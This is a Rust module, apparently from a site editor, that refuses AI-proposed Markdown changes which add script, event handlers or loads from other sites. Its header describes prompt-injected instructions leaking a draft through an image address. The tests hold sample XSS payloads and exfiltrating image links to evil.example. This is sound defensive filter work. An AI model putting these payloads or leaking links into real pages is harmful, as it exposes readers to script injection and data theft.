//! What a model's proposed Markdown may not bring into a post (docs/AGENT-PLAN.md §25).
//!
//! A proposal may not add anything that runs script, or that makes the browser call another site (a picture whose address
//! carries the draft out is how injected instructions leak it). A published page has such parts taken out anyway; a model
//! that offers one is told instead, so nothing it tried reaches the post's source. It is judged on the HTML the renderer
//! makes before anything is taken out, so one walk covers every directive, argument and raw HTML block, and only what
//! the change adds counts: what the post already had is the owner's. A drawing whose words collide or run out of it is
//! refused the same way, with the words named, so a model redraws it before anyone sees it.

use std::collections::HashMap;

use crate::address::{as_an_address, decode};
use crate::catalogue::{self, Scope};
use crate::directive::{self, Node};
use crate::svg::geometry;
use crate::{MarkdownRenderer, NoLinkTargets, Renderer};

/// Elements that run code, load a document or restyle the page.
const ACTIVE_ELEMENTS: [&str; 19] = [
    "applet",
    "base",
    "embed",
    "foreignobject",
    "form",
    "frame",
    "frameset",
    "iframe",
    "link",
    "meta",
    "noscript",
    "object",
    "plaintext",
    "portal",
    "script",
    "style",
    "template",
    "textarea",
    "xmp",
];

/// Attributes whose value is an address the browser may follow or fetch.
const ADDRESS_ATTRIBUTES: [&str; 9] = [
    "action",
    "background",
    "data",
    "formaction",
    "href",
    "poster",
    "src",
    "srcset",
    "xlink:href",
];

/// Longer than any tag a post holds; a longer one is not read further, it is refused.
const MAX_TAG_BYTES: usize = 64 * 1024;

/// What `after` would add to `before` that a model may not, each in words the model can act on. Empty when the change is
/// fine to offer.
pub fn problems(before: &str, after: &str) -> Vec<String> {
    problems_with(&MarkdownRenderer::new(), before, after)
}

/// [`problems`] with a renderer the caller already has (the editor keeps one).
pub fn problems_with(renderer: &MarkdownRenderer, before: &str, after: &str) -> Vec<String> {
    let renderer = &renderer.as_written();
    let mut already: HashMap<String, usize> = HashMap::new();
    for offence in offences(renderer, before) {
        *already.entry(offence).or_default() += 1;
    }
    let mut added = Vec::new();
    for offence in offences(renderer, after) {
        match already.get_mut(&offence) {
            Some(count) if *count > 0 => *count -= 1,
            _ => added.push(offence),
        }
    }
    added
}

fn offences(renderer: &MarkdownRenderer, markdown: &str) -> Vec<String> {
    let mut found = Vec::new();
    for node in directive::parse(markdown).0 {
        let Node::Directive(block) = node else {
            continue;
        };
        match catalogue::find(&block.name) {
            None => found.push(format!(
                "`:::{}` is not a directive of this site",
                block.name
            )),
            Some(spec) if spec.scope == Scope::Page => found.push(format!(
                "`:::{}` is built for one page of the site, not a post",
                spec.name
            )),
            Some(_) => {}
        }
    }
    let html = renderer.render(markdown, &NoLinkTargets).html;
    tag_offences(&html, &mut found);
    drawing_offences(&html, &mut found);
    found
}

/// A drawing a reader could not read: judged on the same rendered page, so it covers every block that holds an SVG. The
/// frames of a player repeat their parts, so each fault counts once.
fn drawing_offences(html: &str, found: &mut Vec<String>) {
    let mut faults: Vec<String> = Vec::new();
    for (start, _) in html.match_indices("<svg") {
        let rest = &html[start..];
        let Some(end) = rest.find("</svg>") else {
            continue;
        };
        for fault in geometry::problems(&rest[..end + "</svg>".len()]) {
            let fault = format!("a drawing where {fault}");
            if !faults.contains(&fault) {
                faults.push(fault);
            }
        }
    }
    found.extend(faults);
}

/// Reads a tag at every `<`, also inside comments and raw text: where the browser's idea of the context could differ from
/// this one, the stricter reading wins. Escaped text holds no `<`, so code samples are never read.
fn tag_offences(html: &str, found: &mut Vec<String>) {
    for (start, _) in html.match_indices('<') {
        let rest = &html[start + 1..];
        if !rest.starts_with(|c: char| c.is_ascii_alphabetic()) {
            continue;
        }
        let Some(tag) = read_tag(rest) else {
            found.push("a tag too long to check".to_owned());
            continue;
        };
        let element = tag.name.as_str();
        if ACTIVE_ELEMENTS.contains(&element) {
            found.push(format!("a `<{element}>` element"));
        }
        for (name, value) in &tag.attributes {
            attribute_offence(element, name, value, found);
        }
    }
}

fn attribute_offence(element: &str, name: &str, value: &str, found: &mut Vec<String>) {
    if name.starts_with("on") {
        found.push(format!("the event handler `{name}`"));
        return;
    }
    if name == "srcdoc" {
        found.push("a `srcdoc` document".to_owned());
        return;
    }
    let plain = as_an_address(value);
    // An SVG animation can set an attribute that the checks above would have refused.
    if name == "attributename" && (plain.starts_with("on") || plain.ends_with("href")) {
        found.push(format!("an animation of `{plain}`"));
        return;
    }
    if name == "style" {
        // CSS reads `\75rl(` as `url(`, so an escape in a proposed style is refused rather than decoded.
        if decode(value).contains('\\') {
            found.push(format!("a style with escapes: `{value}`"));
        } else if loads_elsewhere_in_css(&plain) {
            found.push(format!("a style that loads from another site: `{value}`"));
        }
        return;
    }
    let is_address = ADDRESS_ATTRIBUTES.contains(&name)
        || (matches!(name, "to" | "from" | "values") && plain.contains(':'));
    if !is_address {
        return;
    }
    let loads = matches!(name, "src" | "srcset" | "poster" | "background" | "data")
        || (matches!(name, "href" | "xlink:href")
            && matches!(element, "image" | "use" | "feimage"));
    let runs = plain.starts_with("javascript:")
        || plain.starts_with("vbscript:")
        || (plain.starts_with("data:") && !(loads && plain.starts_with("data:image/")));
    if runs {
        found.push(format!("the address `{value}`"));
        return;
    }
    let another_site = |address: &str| {
        address.starts_with("http:") || address.starts_with("https:") || address.starts_with("//")
    };
    let calls_out = loads
        && if name == "srcset" {
            value
                .split(',')
                .any(|candidate| another_site(&as_an_address(candidate)))
        } else {
            another_site(&plain)
        };
    if calls_out {
        found.push(format!("a load from another site: `{value}`"));
    }
}

fn loads_elsewhere_in_css(style: &str) -> bool {
    if style.contains("@import") || style.contains("expression(") {
        return true;
    }
    style.split("url(").skip(1).any(|inside| {
        let address = inside.trim_start_matches(['"', '\'']);
        !(address.starts_with('#') || address.starts_with('/') && !address.starts_with("//"))
    })
}

struct Tag {
    name: String,
    attributes: Vec<(String, String)>,
}

/// The tag starting at `rest` (just past its `<`), split the way HTML splits it: names end at space, `/` or `>`, and only
/// a quoted value may hold them. `None` when it runs past [`MAX_TAG_BYTES`].
fn read_tag(rest: &str) -> Option<Tag> {
    let mut end = rest.len().min(MAX_TAG_BYTES);
    while !rest.is_char_boundary(end) {
        end -= 1;
    }
    let cut = end < rest.len();
    let text = &rest[..end];
    let ends_name = |c: char| c.is_ascii_whitespace() || c == '/' || c == '>';
    let name_end = text.find(ends_name).unwrap_or(text.len());
    let mut tag = Tag {
        name: text[..name_end].to_ascii_lowercase(),
        attributes: Vec::new(),
    };
    let mut at = &text[name_end..];
    loop {
        at = at.trim_start_matches(|c: char| c.is_ascii_whitespace() || c == '/');
        if at.starts_with('>') {
            return Some(tag);
        }
        if at.is_empty() {
            return (!cut).then_some(tag);
        }
        // A leading `=` belongs to the name.
        let first = at.chars().next().map_or(0, char::len_utf8);
        let length = at[first..]
            .find(|c: char| ends_name(c) || c == '=')
            .map_or(at.len(), |found| found + first);
        let name = at[..length].to_ascii_lowercase();
        at = at[length..].trim_start_matches(|c: char| c.is_ascii_whitespace());
        let mut value = "";
        if let Some(after) = at.strip_prefix('=') {
            let after = after.trim_start_matches(|c: char| c.is_ascii_whitespace());
            match after.chars().next() {
                Some(quote @ ('"' | '\'')) => {
                    let close = after[1..].find(quote);
                    value = &after[1..close.map_or(after.len(), |found| found + 1)];
                    at = close.map_or("", |found| &after[found + 2..]);
                }
                _ => {
                    let length = after
                        .find(|c: char| c.is_ascii_whitespace() || c == '>')
                        .unwrap_or(after.len());
                    value = &after[..length];
                    at = &after[length..];
                }
            }
        }
        tag.attributes.push((name, value.to_owned()));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn refused(after: &str) -> bool {
        !problems("", after).is_empty()
    }

    #[test]
    fn prose_code_and_every_content_block_of_the_registry_pass() {
        for spec in catalogue::DIRECTIVES
            .iter()
            .filter(|spec| spec.scope == Scope::Content)
        {
            assert_eq!(
                problems("", spec.example),
                Vec::<String>::new(),
                "{}",
                spec.name
            );
        }
        let prose = "# Title\n\nA [link](https://example.com) and `<script>`.\n\n```html\n<img src=x onerror=alert(1)>\n```\n\n![local](/uploads/a.png)\n";
        assert_eq!(problems("", prose), Vec::<String>::new());
    }

    #[test]
    fn anything_that_runs_is_refused_wherever_it_hides() {
        for smuggled in [
            "<script>alert(1)</script>",
            "<img src=/a.png onerror=alert(1)>",
            ":::svg\n<svg><a href=\"javascript&#58;alert(1)\"><text>x</text></a></svg>\n:::",
            ":::svg\n<svg><a href=\"java&Tab;script&colon;alert(1)\"><text>x</text></a></svg>\n:::",
            ":::diagram\n<svg><animate attributeName=\"href\" values=\"x\"/></svg>\n:::",
            "<style><!--</style><script>alert(1)</script>",
            "<!-- <a title=\" --> <script>alert(1)</script>",
            "<a href=\"&#x6A;avascript:alert(1)\">x</a>",
            "<iframe srcdoc=\"&lt;p&gt;\"></iframe>",
        ] {
            assert!(refused(smuggled), "{smuggled}");
        }
    }

    /// The renderer shows a tag in a directive's field as typed, so there is nothing in the page to refuse.
    #[test]
    fn a_tag_in_a_directives_field_is_only_text() {
        for typed in [
            ":::aside x <img/onerror=alert(1)>\nHi\n:::",
            ":::meta-pills\n<img src=x onerror=alert(1)> | y\n:::",
        ] {
            assert!(!refused(typed), "{typed}");
            let html = MarkdownRenderer::new().render(typed, &NoLinkTargets).html;
            assert!(!html.contains("<img"), "{html}");
        }
    }

    #[test]
    fn a_picture_from_another_site_is_refused() {
        for remote in [
            "![x](https://evil.example/?q=draft)",
            "<img src=\"//evil.example/a.png\">",
            "<img src=\"\\\\evil.example/a.png\">",
            "<img srcset=\"/a.png 1x, https://evil.example/b.png 2x\">",
            "<div style=\"background:url(https://evil.example/a)\">x</div>",
            "<div style=\"background:u\\72l(https://evil.example/a)\">x</div>",
        ] {
            assert!(refused(remote), "{remote}");
        }
    }

    #[test]
    fn unknown_and_page_only_blocks_are_refused() {
        assert!(refused(":::mystery\nx\n:::"));
        let page_only = catalogue::DIRECTIVES
            .iter()
            .find(|spec| spec.scope == Scope::Page)
            .expect("a page block");
        assert!(refused(page_only.example));
    }

    #[test]
    fn what_the_post_already_had_is_not_held_against_the_change() {
        let owners = "<iframe src=\"https://example.com/demo\"></iframe>";
        let after = format!("{owners}\n\nA new paragraph.");
        assert_eq!(problems(owners, &after), Vec::<String>::new());
        let twice = format!("{owners}\n\n{owners}");
        assert!(!problems(owners, &twice).is_empty());
    }
}
